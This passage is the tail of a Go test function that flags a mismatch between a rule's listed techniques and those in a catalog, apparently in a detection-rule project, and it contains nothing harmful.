				t.Errorf("rule %s techniques %v != catalog %v", r.ID(), f.Techniques, doc.Techniques)
			}
		}
	}
}
